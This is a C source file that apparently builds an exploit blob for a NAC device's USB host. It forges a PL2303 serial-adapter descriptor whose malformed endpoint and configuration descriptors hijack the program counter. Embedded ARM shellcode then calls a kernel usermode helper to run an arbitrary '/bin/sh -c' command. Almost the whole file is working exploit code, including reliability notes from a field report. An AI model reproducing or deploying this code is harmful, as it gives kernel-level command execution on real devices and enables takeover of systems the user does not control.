/* open-my-nac blob builder - builds the config-descriptor exploit blob.
 * Byte-exact port of the verified PC generator. GPL-2.0-only. */
#include <string.h>
#include "nac_builder.h"

#define BLOB_LEN   252
#define PATH_OFF   76
#define DASHC_OFF  84
#define CMD_OFF    87
#define N_EPS      26
#define HIJACK     25
#define R4_CHUNK   17
#define STRIDE     44
#define EXTRA_OFF  32
#define VID        0x067b
#define PID        0x2303
#define WAIT       2               /* UMH_WAIT_PROC */

static void put16(uint8_t *p, uint16_t v) { p[0] = v & 0xff; p[1] = v >> 8; }
static void put32(uint8_t *p, uint32_t v)
{ p[0] = v & 0xff; p[1] = (v >> 8) & 0xff; p[2] = (v >> 16) & 0xff; p[3] = v >> 24; }

const char *nac_build(const char *cmd, uint32_t helper,
                      uint8_t *out, size_t outmax)
{
    uint8_t blob[BLOB_LEN];
    uint8_t data[200];
    uint8_t cfg[700];
    uint8_t eps[256];
    uint8_t dev[18];
    uint8_t cmdb[160];
    uint32_t code[19];
    size_t cmdlen, dlen, argv_off, helper_off, ldr_off, epslen, total, flen, i;

    /* ---- pad_cmd(): trailing spaces until the blob offset is 4-aligned
       (blob byte 0 is the ldr-pc target; odd -> Thumb -> oops) ---- */
    {
        size_t base = strlen(cmd);
        if (base == 0 || base > 143) return "CMD empty or > 143 bytes";
        for (i = 0; i < base; i++)
            if (cmd[i] == 0x00 || cmd[i] == 0x04 || cmd[i] == 0x05)
                return "CMD contains NUL or 04/05 control byte";
        memcpy(cmdb, cmd, base);
        cmdlen = base;
        while ((30 + cmdlen + (N_EPS - 1) * 7) % 4)
            cmdb[cmdlen++] = ' ';
    }

    /* ---- blob data layout ---- */
    dlen = 0;
    memcpy(data + dlen, "/bin/sh", 8); dlen += 8;
    memcpy(data + dlen, "-c", 3);      dlen += 3;
    memcpy(data + dlen, cmdb, cmdlen); dlen += cmdlen;
    data[dlen++] = 0;
    while (dlen % 4) data[dlen++] = 0;
    argv_off   = PATH_OFF + dlen;
    memset(data + dlen, 0, 16);        dlen += 16;   /* argv[0..3], runtime */
    helper_off = PATH_OFF + dlen;
    put32(data + dlen, helper);        dlen += 4;

    memset(blob, 0, sizeof blob);
    if (PATH_OFF + dlen > BLOB_LEN) return "blob too big (CMD too long)";
    memcpy(blob + PATH_OFF, data, dlen);

    /* ---- 19-word code block, executes at EP#25 chunk .extra ---- */
    code[0]  = 0xE3A000FC;                    /* mov r0,#252 == blob header */
    code[1]  = 0xE24F000C;                    /* sub r0,pc,#12  -> r0 = B   */
    code[2]  = 0xE280C000 | (uint32_t)argv_off;
    code[3]  = 0xE2801000 | PATH_OFF;
    code[4]  = 0xE58C1000;                    /* str r1,[ip]     argv[0]    */
    code[5]  = 0xE2801000 | DASHC_OFF;
    code[6]  = 0xE58C1004;                    /* str r1,[ip,#4]  argv[1]    */
    code[7]  = 0xE2801000 | CMD_OFF;
    code[8]  = 0xE58C1008;                    /* str r1,[ip,#8]  argv[2]    */
    code[9]  = 0xE3A01000;
    code[10] = 0xE58C100C;                    /* str r1,[ip,#12] argv[3]=0  */
    code[11] = 0xE590C000 | (uint32_t)helper_off;
    code[12] = 0xE3A03000 | WAIT;
    code[13] = 0xE24F0000 | 60;               /* sub r0,pc,#60   -> r0 = B  */
    code[14] = 0xE2801000 | (uint32_t)argv_off;
    code[15] = 0xE281200C;                    /* envp = &argv[3] = {NULL}   */
    code[16] = 0xE2800000 | PATH_OFF;
    code[17] = 0xE12FFF3C;                    /* blx r12                    */
    code[18] = 0xEAFFFFFE;                    /* b .  spin if it returns    */
    for (i = 0; i < 19; i++) put32(blob + i * 4, code[i]);
    if (!(blob[0] == 0xFC && blob[1] == 0x00)) return "blob header bytes";

    /* ---- endpoint descriptors ---- */
    ldr_off = (HIJACK - R4_CHUNK) * STRIDE + EXTRA_OFF;      /* 0x180 */
    epslen = 0;
    for (i = 0; i < N_EPS; i++) {
        if (i == HIJACK) {
            /* bLength=9, type=5, ep1 IN, attr=0xE2; word@4 = ldr pc,[r4,#off] */
            eps[epslen++] = 9;  eps[epslen++] = 5;  eps[epslen++] = 0x81;
            eps[epslen++] = 0xE2;
            put32(eps + epslen, 0xE594F000 | (uint32_t)ldr_off); epslen += 4;
            eps[epslen++] = 0x00;
        } else {
            eps[epslen++] = 7;  eps[epslen++] = 5;
            eps[epslen++] = (uint8_t)(0x80 | ((i % 15) + 1));
            eps[epslen++] = 0x02;
            eps[epslen++] = 64; eps[epslen++] = 0;   /* wMaxPacketSize = 64 */
            eps[epslen++] = 0;                        /* bInterval           */
        }
    }

    /* ---- config descriptor ---- */
    {
        size_t cl = 0;
        cfg[cl++] = (uint8_t)(2 + cmdlen + 1);       /* CS_INTERFACE payload */
        cfg[cl++] = 0x00;
        memcpy(cfg + cl, cmdb, cmdlen);  cl += cmdlen;
        cfg[cl++] = 0x00;
        cfg[cl++] = 9; cfg[cl++] = 4; cfg[cl++] = 0; cfg[cl++] = 0;  /* iface */
        cfg[cl++] = (uint8_t)N_EPS;
        cfg[cl++] = 0xff; cfg[cl++] = 0xff; cfg[cl++] = 0xff; cfg[cl++] = 0;
        memcpy(cfg + cl, eps, epslen);      cl += epslen;
        memcpy(cfg + cl, blob, BLOB_LEN);   cl += BLOB_LEN;
        total = 9 + cl;
        if (total > 0xffff || total > sizeof cfg) return "config too big";
        memmove(cfg + 9, cfg, cl);
        cfg[0] = 9; cfg[1] = 2;
        put16(cfg + 2, (uint16_t)total);
        /* bmAttributes 0xA0 = bus-powered + REMOTE WAKEUP: the NAC's host port
         * suspends the idle gadget (supports_autosuspend), and a soft
         * disconnect/connect is invisible on a suspended port - the fire must
         * tud_remote_wakeup() first (field report 2026-12-06) */
        cfg[4] = 1; cfg[5] = 1; cfg[6] = 0; cfg[7] = 0xA0; cfg[8] = 50;
    }

    /* ---- device descriptor: fake PL2303 ---- */
    dev[0] = 18; dev[1] = 1;
    put16(dev + 2, 0x0200);
    dev[4] = 0; dev[5] = 0; dev[6] = 0;
    dev[7] = 64;
    put16(dev + 8, VID); put16(dev + 10, PID);
    put16(dev + 12, 0x0600);
    dev[14] = 1; dev[15] = 2; dev[16] = 3;
    dev[17] = 1;

    /* ---- blob file ---- */
    flen = 4 + total + 18;
    if (flen > outmax) return "output buffer too small";
    put32(out, 0);
    memcpy(out + 4, cfg, total);
    memcpy(out + 4 + total, dev, 18);
    return NULL;
}

void nac_view(nac_blob_t *v, const uint8_t *file, size_t file_len)
{
    v->file     = file;
    v->file_len = file_len;
    v->cfg      = file + 4;
    v->cfg_len  = file_len - 22;
    v->dev      = file + file_len - 18;
}
